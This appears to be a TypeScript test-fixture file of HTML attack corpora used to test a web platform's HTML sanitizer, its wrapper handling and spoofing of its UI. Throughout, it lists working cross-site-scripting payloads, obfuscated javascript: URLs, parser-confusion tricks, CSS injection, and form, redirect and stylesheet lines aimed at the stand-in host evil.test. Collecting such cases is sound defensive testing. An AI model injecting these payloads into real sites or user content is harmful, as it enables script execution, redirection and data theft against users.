/**
 * Shared HTML attack corpora. `HTML_ATTACKS` is the sanitizer's classic list; `WRAPPER_ATTACKS`
 * try to break out of the element the platform wraps user HTML in (Additional HTML on stock
 * boxes, custom boxes); `PLATFORM_SPOOFS` try to pass user HTML off as platform UI. Add new
 * cases here so every HTML entry point (sanitizer, Additional HTML, HTML tab, composer,
 * snippets, server save) is tested against them.
 */
export const HTML_ATTACKS = [
  `<script>alert(1)</script>`,
  `<img src=x onerror=alert(1)>`,
  `<svg><script>alert(1)</script></svg>`,
  `<svg onload=alert(1)>`,
  `<a href=" javascript:alert(1)">x</a>`,
  `<a href="JaVaScRiPt:alert(1)">x</a>`,
  `<a href="data:text/html,<script>alert(1)</script>">x</a>`,
  `<iframe src="https://evil.test"></iframe>`,
  `<object data="https://evil.test/x.swf"></object>`,
  `<embed src="https://evil.test/x.swf">`,
  `<form action="https://evil.test"><input name=p></form>`,
  `<style>@import url(https://evil.test/x.css)</style>`,
  `<link rel=stylesheet href="https://evil.test/x.css">`,
  `<meta http-equiv="refresh" content="0;url=https://evil.test">`,
  `<base href="https://evil.test/">`,
  `<div style="background:url(https://evil.test/blocked.png)">x</div>`,
  `<div style="x:1}body{background:url(https://evil.test/x)">x</div>`,
  `<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>`,
  `<noscript><p title="</noscript><img src=x onerror=alert(1)>">`,
  `<img src="https://evil.test/blocked.gif">`,
  `<font face="x;}body{background:url(https://evil.test)">x</font>`,
  `<td bgcolor="red;background:url(https://evil.test)">x</td>`,
  // Added with the HTML tab, composer, snippets and Additional HTML (PRs 30 to 33).
  `<details open ontoggle=alert(1)><summary>x</summary></details>`,
  `<marquee onstart=alert(1)>x</marquee>`,
  `<a href="https://example.test/" onclick="alert(1)" target="_top" rel="opener">x</a>`,
  `<a href="//evil.test/">protocol-relative</a>`,
  `<a href="&#106;avascript:alert(1)">entity</a>`,
  `<a href="java&#x09;script:alert(1)">tab</a>`,
  `<img src="data:image/svg+xml,<svg onload=alert(1)>">`,
  `<img srcset="https://evil.test/x.png 1x" src="https://pics.test/ok.png">`,
  `<p style="background-image:url(javascript:alert(1))">x</p>`,
  `<p style="behavior:url(https://evil.test/x.htc)">x</p>`,
  `<p style="width:expression(alert(1))">x</p>`,
  `<p style="position:fixed;inset:0;z-index:2147483647">overlay</p>`,
  `<p style="color:red&#125;body&#123;background:url(https://evil.test/x)">x</p>`,
  `<template><img src=x onerror=alert(1)></template>`,
  `<textarea></textarea><img src=x onerror=alert(1)>`,
  `<xmp><img src=x onerror=alert(1)></xmp>`,
  `<noembed><img src=x onerror=alert(1)></noembed>`,
  `<plaintext><img src=x onerror=alert(1)>`,
  `<button formaction="https://evil.test">x</button>`,
  `<video src="https://evil.test/x.mp4" autoplay onplay=alert(1)></video>`,
  `<audio src="https://evil.test/x.mp3" autoplay></audio>`,
  `<portal src="https://evil.test"></portal>`,
  `<frameset><frame src="https://evil.test"></frameset>`,
  `<img src=x on\u0000error=alert(1)>`,
  `<IMG SRC=x ONERROR=alert(1)>`,
  `<div data-x="1" aria-hidden="true" contenteditable autofocus tabindex=1 popover>x</div>`,
];

export const WRAPPER_ATTACKS = [
  `</div></div></section><script>alert(1)</script>`,
  `</div></div></section><section class="sc-box box sc-type-box" id="sc-fake"><p>fake box</p></section>`,
  `</main></div></body></html><script>alert(1)</script>`,
  `<!-- unterminated comment`,
  `<!--><img src=x onerror=alert(1)>-->`,
  `<![CDATA[<img src=x onerror=alert(1)>]]>`,
  `<div><div><div>never closed`,
  `<table><tr><td>open table`,
  `<title></title><img src=x onerror=alert(1)>`,
  `<style></style></head><script>alert(1)</script>`,
];

export const PLATFORM_SPOOFS = [
  `<div class="sc-box sc-root sc-extra-html sc-layout">fake platform box</div>`,
  `<div class="sc-blocked-link">fake</div>`,
  `<p id="sc-me">fake prefixed id</p>`,
  `<p id="${"x".repeat(40)}">long id</p>`,
  `<p id="1bad">numeric id</p>`,
  `<p id="a b">spaced id</p>`,
];

/** Elements that must never survive sanitizing. */
export const FORBIDDEN_ELEMENTS = [
  "script", "iframe", "object", "embed", "form", "input", "button", "style", "link", "meta", "base", "svg", "math",
  "template", "textarea", "xmp", "noembed", "plaintext", "video", "audio", "portal", "frame", "frameset", "noscript", "title",
];
